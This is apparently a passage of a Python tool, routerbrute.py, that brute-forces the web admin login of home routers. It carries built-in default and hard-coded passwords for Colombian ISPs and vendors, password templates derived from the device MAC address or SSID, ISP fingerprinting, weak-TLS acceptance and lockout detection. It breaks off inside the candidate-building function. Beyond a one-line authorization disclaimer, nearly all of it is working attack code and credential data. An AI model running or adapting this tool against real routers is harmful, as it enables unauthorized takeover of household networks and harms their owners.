#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
routerbrute.py — auditoría de credenciales de administración de routers.

Prueba combinaciones de usuario/contraseña contra el panel web de un router
(formulario HTML con CSRF o HTTP Basic Auth), con diccionario integrado para
ISPs colombianos y contraseñas derivadas de la MAC del equipo.

Solo contra equipos propios o con autorización escrita.

Ejemplos:
    # ver el diccionario que se generaría (sin atacar)
    python3 routerbrute.py --mac 00:11:22:C1:08:4D --gen

    # probar el panel de un router (autodetecta form o basic)
    python3 routerbrute.py -u http://192.168.1.1 --mac 00:11:22:C1:08:4D

    # limitar a Tigo, 4 hilos, pausa de 0.3s
    python3 routerbrute.py -u http://192.168.1.1 --mac 00:11:22:C1:08:4D \
        --isp tigo --threads 4 --delay 0.3

    # usuario fijo y diccionario propio
    python3 routerbrute.py -u http://192.168.1.1 --mode basic \
        --user admin --passwords-file pass.txt

    # importar CSV públicos de wordlists/ (many-passwords, defaultcreds, ...)
    python3 routerbrute.py -u http://192.168.1.1 --csv many-passwords

    # identificar el operador por el panel o por el SSID (solo GET, sin login)
    python3 routerbrute.py -u https://192.168.1.1/ --detect
    python3 routerbrute.py --detect --ssid Claro-22B6D2

    # detectar el operador y usar su perfil de plantillas automáticamente
    python3 routerbrute.py -u https://192.168.1.1/ --ssid Claro-22B6D2 --isp auto
"""

import argparse
import csv
import json
import os
import random
import re
import socket
import ssl
import subprocess
import sys
import threading
import time
import urllib.parse
from html.parser import HTMLParser

import requests
from requests.adapters import HTTPAdapter

requests.packages.urllib3.disable_warnings()


class LegacyTLSAdapter(HTTPAdapter):
    """Adapter HTTPS tolerante con ONTs viejos.

    Muchos routers (p.ej. Skyworth de Claro) usan TLS 1.0/1.2 con
    renegociación insegura o ciphers débiles; OpenSSL moderno los rechaza.
    Con verify=False ya no se valida el certificado autofirmado.
    """

    def _ctx(self):
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        ctx.options |= ssl.OP_LEGACY_SERVER_CONNECT
        if hasattr(ssl, "OP_IGNORE_UNEXPECTED_EOF"):
            ctx.options |= ssl.OP_IGNORE_UNEXPECTED_EOF
        try:
            # el ONT Skyworth solo negocia TLS 1.2 (con renegociación legacy)
            ctx.minimum_version = ssl.TLSVersion.TLSv1_2
            ctx.maximum_version = ssl.TLSVersion.TLSv1_2
        except (ValueError, OSError):
            pass
        try:
            ctx.set_ciphers("DEFAULT@SECLEVEL=0")
        except ssl.SSLError:
            pass
        return ctx

    def init_poolmanager(self, *args, **kwargs):
        kwargs["ssl_context"] = self._ctx()
        return super().init_poolmanager(*args, **kwargs)

    def proxy_manager_for(self, *args, **kwargs):
        kwargs["ssl_context"] = self._ctx()
        return super().proxy_manager_for(*args, **kwargs)

# ------------------------------ diccionarios -------------------------------

GENERIC_USERS = [
    "admin", "root", "user", "support", "administrator", "Administrator",
    "operator", "telecomadmin", "teleadmin", "superadmin", "guest", "manager",
    "technical", "ubnt", "cisco", "cusadmin", "Customer", "customer",
    "netadmin", "super", "webadmin", "sysadmin", "sysadm", "service",
    "admin1", "admin2", "rootadmin", "telnetadmin", "Epuser", "telecom",
    "blanco", "gestionune", "admin-UN3",
]

ISP_USERS = {
    "tigo": ["admin", "user", "root", "telecomadmin", "teleadmin", "support",
             "cusadmin", "blanco", "gestionune", "admin-UN3", "Administrator"],
    "une": ["gestionune", "admin", "admin-UN3", "cusadmin", "root", "user",
            "Administrator", "Customer", "support"],
    "movistar": ["admin", "user", "root", "support", "telecomadmin", "Administrator"],
    "claro": ["admin", "user", "root", "telecomadmin", "support", "cusadmin",
              "ClaroUsuario", "ClienteCLARO"],
    "etb": ["admin", "Administrator", "user", "Customer", "netadmin", "root", "support"],
    "wom": ["admin", "user", "root"],
    "virgin": ["admin", "user", "root"],
}

GENERIC_PASSWORDS = [
    "admin", "1234", "12345", "123456", "password", "admin123", "admin1234",
    "Admin", "Admin123", "Admin1234", "admin@123", "root", "toor", "guest",
    "user", "support", "changeme", "default", "password1", "Passw0rd",
    "ubnt", "cisco", "enable", "system", "manager", "operator",
    "superadmin", "telecomadmin", "teleadmin", "admintelecom",
    "nE7jA%5m",          # Huawei ONT superadmin
    "aDm8H%MdA",         # Huawei/CMCC
    "CUAdmin", "Admin@huawei", "Huawei@123",
    "12345678", "123456789", "1234567890", "00000000", "11111111",
    "88888888", "adminadmin", "clave", "router", "mi-router",
    # ISP Colombia (Tigo/UNE, Movistar, Claro, ETB, Edatel)
    "aDm1n$TR8r",        # Tigo/Technicolor (usuario blanco)
    "Cpe04Epm",          # UNE (admin)
    "g3sti0nrem0t4", "g3sti0nr3m0t4",   # UNE (gestionune)
    "CM4CC3SS",          # UNE (admin-UN3)
    "d3c0ntr0l",         # UNE (admin)
    "@m3r!c@m0v!l",      # Movistar/Technicolor (admin)
    "Uq-4GIt3M",         # Claro/Hitron-Arris HFC (admin)
    "soporteETB2006", "ClienteETB2006", # ETB (Administrator/Customer)
    "nimdaten",          # ETB/ZTE (netadmin)
    "Edatel*1",          # Edatel/Huawei (Administrator)
    "mso", "msopassword",# Hitron (cusadmin)
]

ISP_PASSWORDS = {
    "tigo": [
        "@tigoune*", "@tigoune", "@tigoune*2024", "@tigoune*2025",
        "tigo", "Tigo", "tigo123", "Tigo123", "Tigo1234",
        "Tigo2023", "Tigo2024", "Tigo2025", "TigoHogar",
        "une", "UNE", "une123", "UNE123", "une2024",
        "aDm1n$TR8r", "Cpe04Epm", "g3sti0nrem0t4", "g3sti0nr3m0t4",
        "CM4CC3SS", "d3c0ntr0l", "Edatel*1",
        "admin", "admin123", "1234",
    ],
    "une": [
        "@tigoune*", "@tigoune", "Cpe04Epm", "g3sti0nrem0t4", "g3sti0nr3m0t4",
        "CM4CC3SS", "d3c0ntr0l", "Edatel*1", "une", "UNE", "une123",
        "UNE123", "une2024", "admin", "admin123", "1234",
    ],
    "movistar": [
        "Movistar123", "Movistar1234", "Movistar2023", "Movistar2024",
        "Movistar2025", "movistar", "Movistar", "MovistarAdmin",
        "movistar123", "@m3r!c@m0v!l", "admin", "admin123", "admin1234",
        "1234", "12345", "MovistarHogar", "MiFibra",
    ],
    "claro": [
        "Claro123", "Claro1234", "Claro2023", "Claro2024", "Claro2025",
        "claro", "Claro", "claro123", "ClaroHogar", "ClaroAdmin",
        "Uq-4GIt3M", "admin", "admin123", "admin1234", "1234", "12345",
    ],
    "etb": [
        "etb", "ETB", "etb123", "Etb123", "ETB123", "etb2024", "Etb2024",
        "soporteETB2006", "ClienteETB2006", "nimdaten", "Edatel*1",
        "admin", "admin123", "1234",
    ],
    "wom": [
        "wom", "WOM", "wom123", "Wom123", "WOM123", "wom2024",
        "admin", "admin123", "1234",
    ],
    "virgin": [
        "virgin", "Virgin", "virgin123", "Virgin123", "admin", "admin123",
    ],
}

# ----------------------- perfiles por operador (ISP) -----------------------
# Cada perfil reúne:
#   user_templates / pass_templates : plantillas derivadas de la MAC o del SSID
#   ssid_re                         : prefijo típico del SSID del operador
#   fingerprints                    : señales (regex -> peso) para identificarlo
#                                     automáticamente desde la página de login
# Los pesos son heurísticos: una marca de fabricante pesa más que una palabra
# genérica, y el SSID del operador confirma el resultado.
ISP_PROFILES = {
    "claro": {
        "label": "Claro Colombia (ONT Skyworth / SDMC / Huawei)",
        "user_templates": ["Wifi@{MAC6}", "wifi@{MAC6}", "WIFI@{MAC6}",
                           "Wifi@{MAC6L}"],
        "pass_templates": ["W1f1s3t.{MAC4}", "W1f1s3t.{MAC4L}",
                           "W1f1s3t.{MAC6}", "W1f1s3t.{MAC6L}",
                           "Wifi@{MAC6}", "Wifi@{MAC6L}",
                           "Claro{MAC4}", "claro{MAC4}", "Cl@ro{MAC4}"],
        "ssid_re": r"^(claro|wifi)[-_ ]?[0-9a-f]{4,6}$",
        "fingerprints": {
            r"SKYWORTH": 45, r"util_skyw": 40, r"SDMC": 35,
            r"index2\.asp": 25, r"Hitron|Touchstone": 20,
            r"\bArris\b": 12, r"Cl@ro": 25, r"\bClaro\b": 30,
            r"HG8010|HG8245|EchoLife": 8,
        },
    },
    "tigo": {
        "label": "Tigo (Huawei HG, Technicolor)",
        "user_templates": ["CPE#{MAC6}", "CPE#{MAC6L}", "cpe#{MAC6L}",
                           "CPE-{MAC6}", "UNE#{MAC6}", "UNE#{MAC6L}"],
        "pass_templates": ["CPE#{MAC6}", "CPE#{MAC6L}", "CPE#{MAC4}",
                           "CPE-{MAC6}", "UNE#{MAC6}", "@tigoune*",
                           "@tigoune", "aDm1n$TR8r"],
        "ssid_re": r"^(tigo|tigoune)[-_ ]?",
        "fingerprints": {
            r"TigoUne": 45, r"\bTigo\b": 35, r"Technicolor": 20,
            r"\bTG\d{3}": 15, r"HG8245|HG8010|EchoLife": 10,
        },
    },
    "une": {
        "label": "UNE (Huawei HG / Technicolor)",
        "user_templates": ["gestionune", "admin-UN3", "CPE#{MAC6}",
                           "UNE#{MAC6}", "cusadmin", "blanco"],
        "pass_templates": ["Cpe04Epm", "g3sti0nrem0t4", "g3sti0nr3m0t4",
                           "CM4CC3SS", "d3c0ntr0l", "CPE#{MAC6}",
                           "UNE#{MAC6}", "@tigoune*", "Edatel*1"],
        "ssid_re": r"^(une|tigoune)[-_ ]?",
        "fingerprints": {
            r"TigoUne": 40, r"\bUNE\b": 30, r"gestionune": 30,
            r"Technicolor": 15, r"\bTG\d{3}": 10,
        },
    },
    "movistar": {
        "label": "Movistar (MitraStar / Nokia / Askey)",
        "user_templates": ["admin", "user", "root"],
        "pass_templates": ["@m3r!c@m0v!l", "Movistar{MAC4}", "movistar{MAC4}",
                           "MiFibra{MAC4}"],
        "ssid_re": r"^(movistar|mifibra|mi\s?fibra)[-_ ]?",
        "fingerprints": {
            r"\bMovistar\b": 40, r"MitraStar": 30, r"MiFibra": 25,
            r"\bNokia\b": 20, r"ASKEY": 20, r"Alcatel": 15,
        },
    },
    "etb": {
        "label": "ETB (ZTE / Fiberhome / Nokia)",
        "user_templates": ["admin", "Administrator", "netadmin", "Customer"],
        "pass_templates": ["soporteETB2006", "ClienteETB2006", "nimdaten",
                           "Edatel*1", "ETB{MAC4}"],
        "ssid_re": r"^(etb|edatel)[-_ ]?",
        "fingerprints": {
            r"\bETB\b": 40, r"Edatel": 25, r"ZXHN": 20, r"\bZTE\b": 15,
            r"Fiberhome": 15,
        },
    },
    "wom": {
        "label": "WOM (Fiberhome / V-SOL)",
        "user_templates": ["admin", "user", "root"],
        "pass_templates": ["WOM{MAC4}", "wom{MAC4}"],
        "ssid_re": r"^wom[-_ ]?",
        "fingerprints": {
            r"\bWOM\b": 40, r"Fiberhome": 20, r"V-?SOL": 20,
        },
    },
    "virgin": {
        "label": "Virgin Mobile Colombia",
        "user_templates": ["admin", "user", "root"],
        "pass_templates": ["Virgin{MAC4}", "virgin{MAC4}"],
        "ssid_re": r"^virgin[-_ ]?",
        "fingerprints": {r"\bVirgin\b": 40},
    },
}

# Fabricante probable a partir del HTML/headers del panel.
VENDOR_FINGERPRINTS = [
    ("Skyworth", r"SKYWORTH|util_skyw|index2\.asp"),
    ("Huawei", r"\bHuawei\b|EchoLife|HG\d{4}"),
    ("ZTE", r"\bZTE\b|ZXHN"),
    ("Technicolor", r"Technicolor|\bTG\d{3}"),
    ("Arris", r"\bArris\b|Touchstone"),
    ("Hitron", r"Hitron"),
    ("SDMC", r"SDMC"),
    ("MitraStar", r"MitraStar"),
    ("Nokia", r"\bNokia\b|Alcatel"),
    ("Fiberhome", r"Fiberhome"),
    ("V-SOL", r"V-?SOL"),
    ("TP-Link", r"TP-?Link|Archer"),
    ("D-Link", r"D-Link|DIR-\d"),
    ("MikroTik", r"MikroTik|RouterOS"),
]

# Plantillas que se rellenan con datos de la MAC / SSID.
# {MAC6} = últimos 6 hex en mayúsculas, {MAC6L} en minúsculas, etc.
DERIVED_TEMPLATES = [
    "CPE#{MAC6}", "CPE#{MAC6L}", "cpe#{MAC6L}",
    "CPE#{MAC4}", "CPE#{MAC4L}",
    "CPE#{MAC8}", "CPE#{MAC8L}",
    "CPE-{MAC6}", "CPE_{MAC6}",
    "UNE#{MAC6}", "UNE#{MAC6L}",
    "@tigoune*",
    # Claro Colombia (ONT SDMC/Huawei): usuario Wifi@<MAC6>,
    # contraseña W1f1s3t.<MAC4>
    "W1f1s3t.{MAC4}", "W1f1s3t.{MAC4L}",
    "W1f1s3t.{MAC6}", "W1f1s3t.{MAC6L}",
    "Wifi@{MAC6}", "Wifi@{MAC6L}",
]

# Usuarios derivados de la MAC (se añaden antes de las listas de ISP).
DERIVED_USER_TEMPLATES = [
    "Wifi@{MAC6}", "wifi@{MAC6}", "WIFI@{MAC6}", "Wifi@{MAC6L}",
]

DEFAULT_SUCCESS_RE = re.compile(
    r"(bienvenido|welcome|logout|cerrar\s+sesi[oó]n|salir|dashboard|"
    r"panel\s+de\s+control|estado\s+del\s+(router|dispositivo)|"
    r"device\s+information|system\s+status|administraci[oó]n|"
    r"configuraci[oó]n|reiniciar|reboot|wireless|wifi\s+settings|"
    r"system\s+information|device\s+status)",
    re.I,
)

DEFAULT_FAIL_RE = re.compile(
    r"(incorrect|inv[aá]lid|credenciales|usuario\s+o\s+contrase|wrong|denied|"
    r"fallid|rechazad|no\s+v[aá]lid|login\s+failed|authentication\s+failed|"
    r"error\s+de\s+autenticaci|contrase[ñn]a\s+incorrecta|"
    r"usuario\s+incorrecto|acceso\s+denegado|unauthorized|forbidden|"
    r"bad\s+password|access\s+denied)",
    re.I,
)

LOCKOUT_RE = re.compile(
    r"(too\s+many|demasiados\s+intentos|bloquead|locked|try\s+again\s+later|"
    r"intente\s+m[aá]s\s+tarde|cuenta\s+bloqueada|rate\s+limit|429)",
    re.I,
)

# Marcadores de éxito que no son texto visible: muchos ONT (Skyworth, ZTE,
# Huawei) confirman el login con JavaScript en vez de una redirección HTTP.
# En la ONT Skyworth, la página de login NO contiene "userPSWST(1)"; solo la
# respuesta con credenciales válidas lo inyecta.
ONT_SUCCESS_RE = re.compile(
    r"(userPSWST\s*\(\s*1\s*\)|"
    r"\"(success|authenticated|loginok)\"\s*:\s*(true|1)|"
    r"var\s+login_?ok\s*=\s*(true|1))",
    re.I,
)


# --------------------------- parseo de formularios -------------------------

class FormParser(HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.forms = []
        self.form = None
        self.textarea = None

    def handle_starttag(self, tag, attrs):
        a = {k: (v if v is not None else "") for k, v in attrs}
        if tag == "form":
            self.form = {
                "action": a.get("action", ""),
                "method": (a.get("method") or "get").lower(),
                "fields": [],
            }
            self.forms.append(self.form)
            return
        if self.form is None:
            return
        if tag == "input":
            name = a.get("name")
            if not name:
                return
            self.form["fields"].append({
                "name": name,
                "type": (a.get("type") or "text").lower(),
                "value": a.get("value", ""),
            })
        elif tag == "textarea":
            name = a.get("name")
            if name:
                self.textarea = {"name": name, "type": "textarea", "value": ""}
                self.form["fields"].append(self.textarea)

    def handle_startendtag(self, tag, attrs):
        self.handle_starttag(tag, attrs)

    def handle_data(self, data):
        if self.textarea is not None:
            self.textarea["value"] += data

    def handle_endtag(self, tag):
        if tag == "textarea":
            self.textarea = None
        elif tag == "form":
            self.form = None


# --------------------------- generación de candidatos ----------------------

def norm_mac(mac):
    h = re.sub(r"[^0-9A-Fa-f]", "", mac or "").upper()
    return h if len(h) in (6, 12) else None


FULL_MAC_RE = re.compile(
    r"(?:[0-9A-Fa-f]{2}[:-]){5}[0-9A-Fa-f]{2}")


def mac6_from(value):
    """Normaliza una MAC (con o sin separadores) a sus últimos 6 hex."""
    h = re.sub(r"[^0-9A-Fa-f]", "", value or "").upper()
    return h[-6:] if len(h) >= 6 else None


def resolve_ip(url):
    """IP de la URL objetivo (o None si no es resoluble)."""
    host = urllib.parse.urlparse(url or "").hostname
    if not host:
        return None
    try:
        infos = socket.getaddrinfo(host, None)
    except OSError:
        return host
    for fam, _, _, _, sa in infos:
        if fam == socket.AF_INET:
            return sa[0]
    return host


def neighbor_mac(ip):
    """MAC del vecino L2 para `ip` (tabla de vecinos/ARP del sistema)."""
    if not ip or ip.startswith("127."):
        return None
    cmds = (["ip", "neigh", "show", ip], ["ip", "neighbor", "show", ip],
            ["arp", "-n", ip])
    for cmd in cmds:
        try:
            out = subprocess.run(cmd, stdout=subprocess.PIPE,
                                 stderr=subprocess.DEVNULL, text=True,
                                 timeout=3).stdout or ""
        except (OSError, subprocess.SubprocessError):
            continue
        m = FULL_MAC_RE.search(out)
        if m:
            mac = re.sub(r"[^0-9A-Fa-f]", "", m.group(0)).upper()
            if mac not in ("000000000000", "FFFFFFFFFFFF"):
                return mac
    try:
        with open("/proc/net/arp", "r", errors="ignore") as fh:
            for line in fh:
                cols = line.split()
                if len(cols) >= 4 and cols[0] == ip and FULL_MAC_RE.match(cols[3]):
                    mac = re.sub(r"[^0-9A-Fa-f]", "", cols[3]).upper()
                    if mac not in ("000000000000", "FFFFFFFFFFFF"):
                        return mac
    except OSError:
        pass
    return None


def context_from(mac, ssid):
    ctx = {}
    h = norm_mac(mac)
    if not h and ssid:
        # muchos SSID terminan en los últimos dígitos del MAC (Claro-22B6D2)
        runs = re.findall(r"[0-9A-Fa-f]+", ssid)
        if runs and len(runs[-1]) >= 6:
            h = runs[-1][-6:].upper()
    if h:
        if len(h) == 6:
            # el usuario pasó solo los últimos 6 dígitos de la MAC
            ctx.update({
                "MAC": h,
                "MAC4": h[-4:], "MAC4L": h[-4:].lower(),
                "MAC6": h, "MAC6L": h.lower(),
                "MAC8": h, "MAC8L": h.lower(),
            })
        else:
            ctx.update({
                "MAC": h,
                "MAC4": h[-4:], "MAC4L": h[-4:].lower(),
                "MAC6": h[-6:], "MAC6L": h[-6:].lower(),
                "MAC8": h[-8:], "MAC8L": h[-8:].lower(),
            })
    if ssid:
        ctx["SSID"] = ssid
        ctx["SSID4"] = ssid[-4:]
    return ctx


def fill_template(tpl, ctx):
    try:
        return tpl.format(**ctx)
    except (KeyError, IndexError, ValueError):
        return None


def parse_isp(value):
    value = (value or "all").strip().lower()
    if value in ("all", "*", "auto", "detect"):
        return list(ISP_PASSWORDS.keys())
    out = [x.strip() for x in value.split(",") if x.strip()]
    bad = [x for x in out if x not in ISP_PASSWORDS]
    if bad:
        raise SystemExit("[-] ISP desconocido: %s (válidos: %s, all, auto)"
                         % (", ".join(bad), ", ".join(ISP_PASSWORDS)))
    return out


# ------------------------ identificación del operador ----------------------

def detect_operator(session, url, args):
    """Puntúa cada ISP con las huellas del panel de login.

    Devuelve un dict con el ranking, el fabricante probable y las evidencias.
    Si `url` es None solo usa el SSID (útil con --detect --ssid).
    """
    hay = ""
    status = None
    final_url = url
    server = ""
    if url:
        try:
            r = session.get(url, timeout=args.timeout, allow_redirects=True)
        except requests.RequestException as e:
            return {"error": str(e), "url": url}
        hay = r.text or ""
        hay += "\n" + "\n".join("%s: %s" % (k, v) for k, v in r.headers.items())
        status, final_url = r.status_code, r.url
        server = r.headers.get("Server", "")
        # si el panel redirige por JavaScript a su página de login, leerla
        for _ in range(2):
            if _find_login_form(hay) is not None:
                break
            dst = js_redirect(hay, final_url)
            if not dst:
                break
            try:
                r2 = session.get(dst, timeout=args.timeout, allow_redirects=True)
            except requests.RequestException:
                break
            hay += "\n" + (r2.text or "")
            hay += "\n" + "\n".join("%s: %s" % (k, v) for k, v in r2.headers.items())
            final_url, status = r2.url, r2.status_code
    if args.ssid:
        hay += "\n" + args.ssid
    if not hay.strip():
        return {"error": "sin datos para identificar (ni URL ni SSID)", "url": url}

    macs = []
    for m in FULL_MAC_RE.finditer(hay):
        mac = re.sub(r"[^0-9A-Fa-f]", "", m.group(0)).upper()
        if mac not in macs and mac not in ("000000000000", "FFFFFFFFFFFF"):
            macs.append(mac)

    scores, evidence = {}, {}
    for isp, prof in ISP_PROFILES.items():
        for pat, weight in prof.get("fingerprints", {}).items():
            if re.search(pat, hay, re.I):
                scores[isp] = scores.get(isp, 0) + weight
                evidence.setdefault(isp, []).append(pat)
        rx = prof.get("ssid_re")
        if args.ssid and rx and re.search(rx, args.ssid.strip(), re.I):
            scores[isp] = scores.get(isp, 0) + 40
            evidence.setdefault(isp, []).append("ssid:%s" % args.ssid)

    ranked = sorted(scores.items(), key=lambda kv: (-kv[1], kv[0]))
    vendor = None
    for name, rx in VENDOR_FINGERPRINTS:
        if re.search(rx, hay, re.I):
            vendor = name
            break
    titles = re.findall(r"<title>(.*?)</title>", hay, re.S | re.I)
    return {
        "url": final_url,
        "status": status,
        "server": server,
        "title": re.sub(r"\s+", " ", titles[-1]).strip() if titles else "",
        "vendor": vendor,
        "isp": ranked[0][0] if ranked else None,
        "score": ranked[0][1] if ranked else 0,
        "ranked": ranked,
        "evidence": evidence,
        "macs": macs,
    }


def print_operator_report(info, args):
    if info.get("error"):
        print("[!] no se pudo identificar el operador: %s" % info["error"],
              file=sys.stderr)
        return
    isp = info.get("isp")
    score = info.get("score", 0)
    label = ISP_PROFILES.get(isp, {}).get("label", isp or "desconocido")
    print("[*] operador probable : %s%s"
          % (label, "  (%d pts)" % score if score else ""))
    if info.get("vendor"):
        print("[*] fabricante        : %s" % info["vendor"])
    if info.get("title"):
        print("[*] título del panel  : %s" % info["title"])
    if info.get("url"):
        print("[*] login             : %s  (HTTP %s)" % (info["url"], info["status"]))
    if info.get("server"):
        print("[*] servidor          : %s" % info["server"])
    if info.get("evidence"):
        for isp_name, evs in sorted(info["evidence"].items(),
                                    key=lambda kv: -info["score"] if kv[0] == isp else 0):
            print("[*] señales %-10s: %s" % (isp_name, ", ".join(evs)))
    if score < 25:
        print("[!] confianza baja: indica el operador con --isp o añade --ssid")
    elif len(info.get("ranked") or []) > 1:
        second, sscore = info["ranked"][1]
        if sscore >= score - 5:
            print("[!] empate con %s (%d pts): revisa el panel antes de elegir"
                  % (second, sscore))


# ---------------------- flujo automático (--auto) --------------------------

def report_found(found, saved_path=None):
    """Aviso inequívoco de credenciales válidas (banner + campana + notify)."""
    rule = "=" * 66
    if sys.stdout.isatty():
        print("\a", end="", flush=True)
    print("\n%s" % rule)
    print("[+] CREDENCIALES VÁLIDAS ENCONTRADAS")
    for i, f in enumerate(found, 1):
        if len(found) > 1:
            print("  [%d]" % i)
        print("    Usuario    : %s" % f["user"])
        print("    Contraseña : %s" % f["password"])
        print("    URL        : %s" % f["url"])
    if saved_path:
        print("    Guardado en: %s" % saved_path)
    print("%s" % rule, flush=True)
    if (os.environ.get("DISPLAY") or os.environ.get("WAYLAND_DISPLAY")):
        msg = "; ".join("%s / %s" % (f["user"], f["password"])
                        for f in found)
        try:
            subprocess.run(
                ["notify-send", "-a", "routerbrute",
                 "Credenciales encontradas", msg],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                timeout=3)
        except (OSError, subprocess.SubprocessError):
            pass


def resolve_auto_mac(args, operator):
    """Obtiene la MAC del router y devuelve (MAC6, fuente, MAC completa).

    Prioridad: --mac explícito > MAC visible en el panel (HTML/cabeceras) >
    sufijo hex del --ssid > tabla de vecinos/ARP del sistema para la IP.
    """
    if args.mac:
        h = norm_mac(args.mac)
        if h:
            return h[-6:], "argumento --mac", (h if len(h) == 12 else None)
    for m in (operator or {}).get("macs") or []:
        h = norm_mac(m)
        if h:
            return h[-6:], "panel", (h if len(h) == 12 else None)
    if args.ssid:
        runs = re.findall(r"[0-9A-Fa-f]+", args.ssid)
        if runs and len(runs[-1]) >= 6:
            return runs[-1][-6:].upper(), "sufijo del SSID", None
    ip = resolve_ip(args.login_url or args.url)
    mac = neighbor_mac(ip)
    if mac:
        return mac[-6:], "tabla de vecinos/ARP (%s)" % ip, mac
    return None, None, None


def auto_priority_pairs(args, mac6, isps):
    """Pares (usuario, clave) derivados de la MAC, en orden de intento.

    Primero el par exacto del perfil del operador (p.ej. Claro:
    Wifi@<MAC6> / W1f1s3t.<MAC4>) y luego variantes del último dígito
    hexadecimal de la MAC (±1, ±2, ±3) por si la MAC de la tabla ARP/WiFi no
    es la misma que usa el operador para derivar la contraseña.
    """
    pairs, seen = [], set()

    def add(ctx_mac6):
        ctx = context_from(ctx_mac6, args.ssid)
        for isp in isps:
            prof = ISP_PROFILES.get(isp, {})
            ut = prof.get("user_templates") or []
            pt = prof.get("pass_templates") or []
            if not ut or not pt:
                continue
            u = fill_template(ut[0], ctx)
            p = fill_template(pt[0], ctx)
            if u and p and (u, p) not in seen:
                seen.add((u, p))
                pairs.append((u, p))

    add(mac6)
    try:
        nib = int(mac6[-1], 16)
    except (ValueError, IndexError):
        return pairs
    for delta in (1, -1, 2, -2, 3, -3):
        add(mac6[:-1] + ("%X" % ((nib + delta) % 16)))
    return pairs


# -------------------------- importación de CSV -----------------------------

CSV_ALIASES = {
    "many-passwords": "many-passwords.csv",
    "defaultcreds": "defaultcreds-cheat-sheet.csv",
    "default-creds": "defaultcreds-cheat-sheet.csv",
    "drumworks": "drumworks-router-default-passwords.csv",
    "router-default-passwords": "drumworks-router-default-passwords.csv",
    "seclists": "seclists/default-credentials/default-passwords.csv",
    "default-passwords": "seclists/default-credentials/default-passwords.csv",
}

CSV_USER_COLS = ("username", "user", "login", "default_username", "user name")
CSV_PASS_COLS = ("password", "pass", "passwd", "pwd", "default_password",
                 "pass word")
CSV_PLACEHOLDERS = {"<blank>", "<none>", "(blank)", "(none)", "(empty)",
                    "none", "n/a", "-"}


def resolve_csv(value):
    """Ruta directa, alias conocido o fichero dentro de wordlists/."""
    base = os.path.join(os.path.dirname(os.path.abspath(__file__)), "wordlists")
    candidates = [value]
    if value in CSV_ALIASES:
        candidates.append(os.path.join(base, CSV_ALIASES[value]))
    if not os.path.isabs(value):
        candidates.append(os.path.join(base, value))
        candidates.append(os.path.join(base, value + ".csv"))
        if os.path.isdir(base):
            low = value.lower()
            for fn in sorted(os.listdir(base)):
                if low in fn.lower() and fn.lower().endswith(".csv"):
                    candidates.append(os.path.join(base, fn))
    for c in candidates:
        if os.path.isfile(c):
            return c
    return None


def read_csv(path):
    """Lee un CSV con cabeceras y devuelve (usuarios, contraseñas) únicos."""
    users, pws = [], []
    seen_u, seen_p = set(), set()
    try:
        with open(path, "r", encoding="utf-8-sig", errors="replace", newline="") as fh:
            sample = fh.read(8192)
            fh.seek(0)
            first = sample.splitlines()[0] if sample else ""
            counts = {d: first.count(d) for d in (",", ";", "\t")}
            delimiter = max(counts, key=counts.get) if any(counts.values()) else ","
            reader = csv.DictReader(fh, delimiter=delimiter)
            if not reader.fieldnames:
                print("[!] CSV vacío: %s" % path, file=sys.stderr)
                return users, pws
            cols = {f.strip().lower(): f for f in reader.fieldnames if f}
            ucol = next((cols[k] for k in CSV_USER_COLS if k in cols), None)
            pcol = next((cols[k] for k in CSV_PASS_COLS if k in cols), None)
            if not ucol and not pcol:
                print("[!] %s: sin columnas de usuario/contraseña (cabeceras: %s)"
                      % (path, ", ".join(str(f) for f in reader.fieldnames)),
                      file=sys.stderr)
                return users, pws
            for row in reader:
                if ucol:
                    v = (row.get(ucol) or "").strip()
                    if v and v.lower() not in CSV_PLACEHOLDERS and v not in seen_u:
                        seen_u.add(v)
                        users.append(v)
                if pcol:
                    v = (row.get(pcol) or "").strip()
                    if v and v.lower() not in CSV_PLACEHOLDERS and v not in seen_p:
                        seen_p.add(v)
                        pws.append(v)
    except OSError as e:
        raise SystemExit("[-] no se pudo abrir el CSV %s: %s" % (path, e))
    return users, pws


def build_candidates(args):
    ctx = context_from(args.mac, args.ssid)
    isps = parse_isp(args.isp)

    users = []
    seen_u = set()
    pws = []
    seen_p = set()

    def add_u(u):
        u = (u or "").strip()
        if u and u not in seen_u:
            seen_u.add(u)
            users.append(u)
            return True
        return False

    def add_p(p):
        if p is None:
            return False
        p = p.rstrip("\r\n").strip()
        if p != "" and p not in seen_p:
            seen_p.add(p)
            pws.append(p)
            return True
        return False

    # CSV externos (se cargan ya para intercalarlos en orden)
    derive_only = bool(getattr(args, "derive", False))
    csv_data = []
    if not derive_only:
        for value in (getattr(args, "csv", None) or []):
            path = resolve_csv(value)
            if not path:
                raise SystemExit("[-] CSV no encontrado: %s (ruta o nombre de "
                                 "wordlists/: many-passwords, defaultcreds, "
                                 "drumworks, seclists)" % value)
            cu, cp = read_csv(path)
            csv_data.append([path, cu, cp, 0, 0])

    # usuarios: explícitos > fichero > ISP > genéricos > CSV (los del CSV al final)
    if args.user:
        for u in args.user:
            add_u(u)
    if args.users_file:
        with open(args.users_file, "r", errors="ignore") as fh:
            for line in fh:
                add_u(line.rstrip("\r\n"))
    # usuarios derivados de MAC/SSID: primero los del perfil del operador
    if ctx:
        for isp in isps:
            for t in ISP_PROFILES.get(isp, {}).get("user_templates", []):
                add_u(fill_template(t, ctx))
        for t in list(DERIVED_USER_TEMPLATES) + list(args.user_pattern or []):
            add_u(fill_template(t, ctx))
    else:
        for t in (args.user_pattern or []):
            if "{" not in t:
                add_u(t)
    if not derive_only:
        for isp in isps:
            for u in ISP_USERS.get(isp, []):
                add_u(u)
        for u in GENERIC_USERS:
            add_u(u)
        for st in csv_data:
            st[3] = sum(1 for u in st[1] if add_u(u))

    # contraseñas: explícitas > ficheros > derivadas MAC/SSID > ISP > CSV > genéricas
    if args.password:
        for p in args.password:
            add_p(p)
    for f in (args.passwords_file or []):
        with open(f, "r", errors="ignore") as fh:
            for line in fh:
                add_p(line)

    # derivadas de MAC/SSID: primero las del perfil del operador (las más
    # probables), luego las globales de Tigo/UNE/Claro y las de --pattern
    if ctx:
        for isp in isps:
            for t in ISP_PROFILES.get(isp, {}).get("pass_templates", []):
                add_p(fill_template(t, ctx))
        templates = list(DERIVED_TEMPLATES) + list(args.pattern or [])
        for t in templates:
            add_p(fill_template(t, ctx))
    else:
